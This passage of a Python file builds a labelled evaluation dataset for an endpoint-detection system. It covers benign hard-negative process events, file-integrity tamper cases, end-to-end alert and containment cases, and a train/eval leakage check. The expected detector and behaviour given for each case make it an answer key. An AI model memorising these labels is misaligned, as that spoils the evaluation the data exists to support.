            "expected_detector": "none",
            "expected_behavior": "no_alert",
            "rationale": "Signed software installation workflow using learned benign sequence steps at hour 17.",
            "expected_provenance": {"detection_source": "none"},
            "session_key": "sess_eval_d03",
            "sequence": [
                {"source": "process", "action": "process_created", "name": "msiexec.exe", "process_name": "msiexec.exe", "parent_name": "services.exe", "parent_path": r"C:\Windows\System32\services.exe", "path": r"C:\Windows\System32\msiexec.exe", "command_line": "msiexec.exe /i corp_patch.msi /qn", "size_bytes": 158000, "hour": 17, "connections": [], "signer_status": "valid"},
                {"source": "file", "action": "file_executed", "name": "trustedinstaller.exe", "process_name": "trustedinstaller.exe", "parent_name": "services.exe", "parent_path": r"C:\Windows\System32\services.exe", "path": r"C:\Windows\servicing\TrustedInstaller.exe", "command_line": "TrustedInstaller.exe", "size_bytes": 212000, "hour": 17, "connections": [], "signer_status": "valid"},
                {"source": "process", "action": "process_terminated", "name": "msiexec.exe", "process_name": "msiexec.exe", "parent_name": "services.exe", "parent_path": r"C:\Windows\System32\services.exe", "path": r"C:\Windows\System32\msiexec.exe", "command_line": "msiexec.exe /i corp_patch.msi /qn", "size_bytes": 158000, "hour": 17, "connections": [], "signer_status": "valid"},
            ],
        },
        {
            "id": "D04_missing_telemetry_normal",
            "group": "D_ml_hard_negatives",
            "partition": "eval",
            "host_group": "Host-Eval-C",
            "time_period": "T2_eval",
            "label": "benign",
            "expected_detector": "none",
            "expected_behavior": "no_alert",
            "rationale": "Missing network telemetry during normal benign signed editor work must not raise false positives.",
            "expected_provenance": {"detection_source": "none"},
            "event": {
                "id": "D04_missing_telemetry_normal",
                "source": "process",
                "action": "process_created",
                "name": "notepad.exe",
                "process_name": "notepad.exe",
                "parent_name": "explorer.exe",
                "parent_path": r"C:\Windows\explorer.exe",
                "path": r"C:\Windows\System32\notepad.exe",
                "command_line": "notepad.exe notes.txt",
                "size_bytes": 228000,
                "hour": 10,
                "connections": [],
                "signer_status": "valid",
                "data_availability": {
                    "connections": "UNAVAILABLE (sensor_restarting)",
                    "parent_ancestry": "AVAILABLE",
                },
                "host_group": "Host-Eval-C",
                "time_period": "T2_eval",
            },
        },
        {
            "id": "D05_rare_legitimate_diagnostics_sequence",
            "group": "D_ml_hard_negatives",
            "partition": "eval",
            "host_group": "Host-Eval-C",
            "time_period": "T2_eval",
            "label": "benign",
            "expected_detector": "none",
            "expected_behavior": "no_alert",
            "rationale": "Benign diagnostic browsing sequence following learned process -> net -> file -> term pattern.",
            "expected_provenance": {"detection_source": "none"},
            "session_key": "sess_eval_d05",
            "sequence": [
                {"source": "process", "action": "process_created", "name": "msedge.exe", "process_name": "msedge.exe", "parent_name": "explorer.exe", "parent_path": r"C:\Windows\explorer.exe", "path": r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe", "command_line": "msedge.exe --diag", "size_bytes": 3010000, "hour": 13, "connections": [{"raddr": ("127.0.0.1", 8080)}], "signer_status": "valid"},
                {"source": "network", "action": "network_connect", "name": "msedge.exe", "process_name": "msedge.exe", "parent_name": "explorer.exe", "parent_path": r"C:\Windows\explorer.exe", "path": r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe", "command_line": "msedge.exe --diag", "size_bytes": 3010000, "hour": 13, "connections": [{"raddr": ("127.0.0.1", 8080)}], "signer_status": "valid"},
                {"source": "file", "action": "file_created", "name": "msedge.exe", "process_name": "msedge.exe", "parent_name": "explorer.exe", "parent_path": r"C:\Windows\explorer.exe", "path": r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe", "command_line": "msedge.exe --diag", "size_bytes": 3010000, "hour": 13, "connections": [{"raddr": ("127.0.0.1", 8080)}], "signer_status": "valid"},
            ],
        },
        {
            "id": "D06_lookalike_benign_dev_binary",
            "group": "D_ml_hard_negatives",
            "partition": "eval",
            "host_group": "Host-Eval-B",
            "time_period": "T2_eval",
            "label": "benign",
            "expected_detector": "none",
            "expected_behavior": "no_alert",
            "rationale": "Daytime signed utility with moderate size/entropy and zero external traffic (hard negative near boundary).",
            "expected_provenance": {"detection_source": "none"},
            "event": {
                "id": "D06_lookalike_benign_dev_binary",
                "source": "process",
                "action": "process_created",
                "name": "python.exe",
                "process_name": "python.exe",
                "parent_name": "code.exe",
                "parent_path": r"C:\Program Files\VSCode\Code.exe",
                "path": r"C:\Python313\python.exe",
                "command_line": "python.exe -m json.tool schema.json",
                "size_bytes": 135000,
                "hour": 15,
                "connections": [],
                "signer_status": "valid",
                "data_availability": {"connections": "AVAILABLE", "parent_ancestry": "AVAILABLE"},
                "host_group": "Host-Eval-B",
                "time_period": "T2_eval",
            },
        },
    ]


def build_group_e_integrity_cases() -> List[Dict[str, Any]]:
    """Group E: File integrity and seal/manifest tamper evaluation specs."""
    return [
        {"id": "E01_unchanged_file", "group": "E_file_integrity", "partition": "eval", "host_group": "Host-Eval-B", "time_period": "T2_eval", "label": "intact", "expected_detector": "integrity", "expected_behavior": "no_alert", "rationale": "Unchanged monitored file matches baseline SHA-256.", "expected_provenance": {"detection_source": "integrity"}},
        {"id": "E02_content_modification", "group": "E_file_integrity", "partition": "eval", "host_group": "Host-Eval-B", "time_period": "T2_eval", "label": "tampered", "expected_detector": "integrity", "expected_behavior": "alert_with_expected_and_observed_sha256", "rationale": "Modified monitored file emits changed-file integrity finding with both hashes.", "expected_provenance": {"detection_source": "integrity"}},
        {"id": "E03_file_replacement", "group": "E_file_integrity", "partition": "eval", "host_group": "Host-Eval-B", "time_period": "T2_eval", "label": "tampered", "expected_detector": "integrity", "expected_behavior": "alert_with_expected_and_observed_sha256", "rationale": "Replaced file produces SHA-256 mismatch finding.", "expected_provenance": {"detection_source": "integrity"}},
        {"id": "E04_missing_file", "group": "E_file_integrity", "partition": "eval", "host_group": "Host-Eval-B", "time_period": "T2_eval", "label": "tampered", "expected_detector": "integrity", "expected_behavior": "alert_missing_file_with_expected_sha256", "rationale": "Deleted monitored file reports missing path and expected baseline hash.", "expected_provenance": {"detection_source": "integrity"}},
        {"id": "E05_unexpected_file", "group": "E_file_integrity", "partition": "eval", "host_group": "Host-Eval-B", "time_period": "T2_eval", "label": "tampered", "expected_detector": "integrity", "expected_behavior": "alert_unexpected_file", "rationale": "Unexpected file added under protected directory triggers unexpected-file finding.", "expected_provenance": {"detection_source": "integrity"}},
        {"id": "E06_unauthorized_manifest_or_seal_change", "group": "E_file_integrity", "partition": "eval", "host_group": "Host-Eval-B", "time_period": "T2_eval", "label": "tampered", "expected_detector": "integrity", "expected_behavior": "reject_tampered_seal_and_manifest", "rationale": "Stripped/forged HMAC or SHA-256 change on manifest/seal is rejected and reported degraded.", "expected_provenance": {"detection_source": "integrity"}},
        {"id": "E07_authorized_update_and_reseal", "group": "E_file_integrity", "partition": "eval", "host_group": "Host-Eval-B", "time_period": "T2_eval", "label": "intact", "expected_detector": "integrity", "expected_behavior": "authorized_reseal_succeeds_and_audits", "rationale": "Authorized component reseal updates only targeted seal entry and verifies cleanly.", "expected_provenance": {"detection_source": "integrity"}},
        {"id": "E08_concurrent_scan_update_boundary", "group": "E_file_integrity", "partition": "eval", "host_group": "Host-Eval-B", "time_period": "T2_eval", "label": "intact", "expected_detector": "integrity", "expected_behavior": "thread_safe_baseline_consistency", "rationale": "Concurrent scan and authorized baseline updates remain serialized without corruption.", "expected_provenance": {"detection_source": "integrity"}},
    ]


def build_group_f_end_to_end_cases() -> List[Dict[str, Any]]:
    """Group F: End-to-end API, DB, audit ledger, deduplication, and containment guardrail cases."""
    return [
        {"id": "F01_yara_persisted_yara_provenance", "group": "F_end_to_end", "partition": "eval", "host_group": "Host-Eval-B", "time_period": "T2_eval", "label": "malicious_synthetic_marker", "expected_detector": "yara", "expected_behavior": "single_persisted_yara_alert_no_ml_duplicate", "rationale": "YARA match persists once with YARA provenance and skips duplicate ML evaluation.", "expected_provenance": {"detection_source": "yara"}},
        {"id": "F02_yara_miss_if_alert", "group": "F_end_to_end", "partition": "eval", "host_group": "Host-Eval-B", "time_period": "T2_eval", "label": "anomalous", "expected_detector": "isolation_forest", "expected_behavior": "persisted_if_alert_no_containment", "rationale": "Signature miss with anomalous process features persists IF alert without containment.", "expected_provenance": {"detection_source": "isolation_forest"}},
        {"id": "F03_yara_miss_lstm_alert", "group": "F_end_to_end", "partition": "eval", "host_group": "Host-Eval-B", "time_period": "T2_eval", "label": "anomalous", "expected_detector": "lstm", "expected_behavior": "persisted_lstm_alert_no_containment", "rationale": "Signature miss with anomalous event sequence persists LSTM alert without containment.", "expected_provenance": {"detection_source": "lstm"}},
        {"id": "F04_benign_event_no_alert", "group": "F_end_to_end", "partition": "eval", "host_group": "Host-Eval-B", "time_period": "T2_eval", "label": "benign", "expected_detector": "none", "expected_behavior": "zero_alerts", "rationale": "Benign event yields zero alerts in DB and API.", "expected_provenance": {"detection_source": "none"}},
        {"id": "F05_duplicate_event_deduplicated", "group": "F_end_to_end", "partition": "eval", "host_group": "Host-Eval-B", "time_period": "T2_eval", "label": "malicious_synthetic_marker", "expected_detector": "yara", "expected_behavior": "deduplicated_alert_and_stable_polling_cursor", "rationale": "Duplicate event does not create duplicate alerts; repeat cursor polling yields empty delta.", "expected_provenance": {"detection_source": "yara"}},
        {"id": "F06_ml_only_cannot_contain", "group": "F_end_to_end", "partition": "eval", "host_group": "Host-Eval-B", "time_period": "T2_eval", "label": "anomalous", "expected_detector": "isolation_forest", "expected_behavior": "containment_blocked_http_403", "rationale": "ML-only finding cannot trigger quarantine or termination via backend or API.", "expected_provenance": {"detection_source": "isolation_forest"}},
        {"id": "F07_db_or_audit_failure_fail_closed", "group": "F_end_to_end", "partition": "eval", "host_group": "Host-Eval-B", "time_period": "T2_eval", "label": "tampered", "expected_detector": "audit_integrity", "expected_behavior": "accurate_error_and_fail_closed", "rationale": "DB failure reports error accurately; compromised ledger fails closed on containment/policy updates.", "expected_provenance": {"detection_source": "integrity"}},
    ]


def build_dataset_manifest() -> Dict[str, Any]:
    """Assemble the complete versioned, deterministic dataset manifest."""
    if_train, lstm_train, train_records = build_ml_training_baseline()
    group_a = build_group_a_yara_positives()
    group_b = build_group_b_yara_hard_negatives()
    group_c = build_group_c_ml_positives()
    group_d = build_group_d_ml_hard_negatives()
    group_e = build_group_e_integrity_cases()
    group_f = build_group_f_end_to_end_cases()

    all_records = train_records + group_a + group_b + group_c + group_d + group_e + group_f
    canonical = json.dumps(all_records, sort_keys=True)
    digest = hashlib.sha256(canonical.encode("utf-8")).hexdigest()

    return {
        "dataset_version": DATASET_VERSION,
        "schema_version": SCHEMA_VERSION,
        "seed": GENERATOR_SEED,
        "content_sha256": digest,
        "validation_disclaimer": VALIDATION_DISCLAIMER,
        "split_policy": {
            "method": "host_group_and_time_period",
            "train_hosts": ["Host-Train-A"],
            "train_time_periods": ["T1_baseline"],
            "eval_hosts": ["Host-Eval-B", "Host-Eval-C"],
            "eval_time_periods": ["T2_eval"],
        },
        "group_counts": {
            "training_baseline": len(train_records),
            "A_yara_positives": len(group_a),
            "B_yara_hard_negatives": len(group_b),
            "C_ml_anomaly_positives": len(group_c),
            "D_ml_hard_negatives": len(group_d),
            "E_file_integrity": len(group_e),
            "F_end_to_end": len(group_f),
            "total": len(all_records),
        },
        "training_if_count": len(if_train),
        "training_lstm_count": len(lstm_train),
        "records": all_records,
    }


def _event_fingerprint(ev: Dict[str, Any]) -> Tuple[Any, ...]:
    """Build exact feature-level fingerprint to detect duplicate or near-duplicate events."""
    return (
        str(ev.get("process_name", "")).lower(),
        str(ev.get("parent_name", "")).lower(),
        int(round(float(ev.get("size_bytes", 0)) / 1000.0)),
        int(ev.get("hour", 0)),
        str(ev.get("signer_status", "unknown")).lower(),
        tuple(sorted(str(c) for c in ev.get("connections", []))),
    )


def detect_train_eval_leakage(manifest: Dict[str, Any]) -> Dict[str, Any]:
    """Check for partition, host/time, exact, or near-duplicate overlap between train and eval."""
    records = manifest.get("records", [])
    train_hosts: Set[str] = set()
    eval_hosts: Set[str] = set()
    train_periods: Set[str] = set()
    eval_periods: Set[str] = set()
    train_ids: Set[str] = set()
    eval_ids: Set[str] = set()
    train_if_fps: Set[Tuple[Any, ...]] = set()
    eval_if_fps: Set[Tuple[Any, ...]] = set()
    train_seqs: Set[Tuple[Any, ...]] = set()
    eval_seqs: Set[Tuple[Any, ...]] = set()

    for rec in records:
        part = rec.get("partition")
        host = str(rec.get("host_group", ""))
        period = str(rec.get("time_period", ""))
        rec_id = str(rec.get("id", ""))
        if part == "train":
            train_hosts.add(host)
            train_periods.add(period)
            train_ids.add(rec_id)
            if "sample" in rec:
                train_if_fps.add(_event_fingerprint(rec["sample"]))
            if "sequence" in rec:
                train_seqs.add(tuple(tuple(x) if isinstance(x, (list, tuple)) else str(x).lower() for x in rec["sequence"]))
        elif part == "eval":
            eval_hosts.add(host)
            eval_periods.add(period)
            eval_ids.add(rec_id)
            if "event" in rec:
                eval_if_fps.add(_event_fingerprint(rec["event"]))
            if "sequence" in rec:
                for step in rec["sequence"]:
                    if isinstance(step, dict):
                        eval_if_fps.add(_event_fingerprint(step))
                tokens = tuple(
                    (str(step.get("source", "")).lower(), str(step.get("action", "")).lower())
                    if isinstance(step, dict) else str(step).lower()
                    for step in rec["sequence"]
                )
                eval_seqs.add(tokens)

    host_overlap = sorted(train_hosts & eval_hosts)
    period_overlap = sorted(train_periods & eval_periods)
    id_overlap = sorted(train_ids & eval_ids)
    if_fp_overlap = sorted(str(x) for x in (train_if_fps & eval_if_fps))
    seq_overlap = sorted(list(x) for x in (train_seqs & eval_seqs))

    leakage_detected = any([host_overlap, period_overlap, id_overlap, if_fp_overlap, seq_overlap])
    return {
        "leakage_detected": leakage_detected,
        "host_overlap": host_overlap,
        "period_overlap": period_overlap,
        "id_overlap": id_overlap,
        "if_near_duplicate_overlap": if_fp_overlap,
        "sequence_exact_overlap": seq_overlap,
    }


def write_dataset_manifest(output_path: str) -> Dict[str, Any]:
    """Generate and persist evaluation/dataset_manifest.json deterministically."""
    manifest = build_dataset_manifest()
    os.makedirs(os.path.dirname(os.path.abspath(output_path)), exist_ok=True)
    with open(output_path, "w", encoding="utf-8", newline="\n") as fh:
        json.dump(manifest, fh, indent=2, sort_keys=False)
    return manifest


if __name__ == "__main__":
    out_file = os.path.join(os.path.dirname(os.path.abspath(__file__)), "dataset_manifest.json")
    manifest_data = write_dataset_manifest(out_file)
    leak = detect_train_eval_leakage(manifest_data)
    print(f"Manifest written: {out_file}")
    print(f"Version: {manifest_data['dataset_version']} | Counts: {manifest_data['group_counts']}")
    print(f"Leakage check: {leak}")
    if leak["leakage_detected"]:
        raise SystemExit(1)
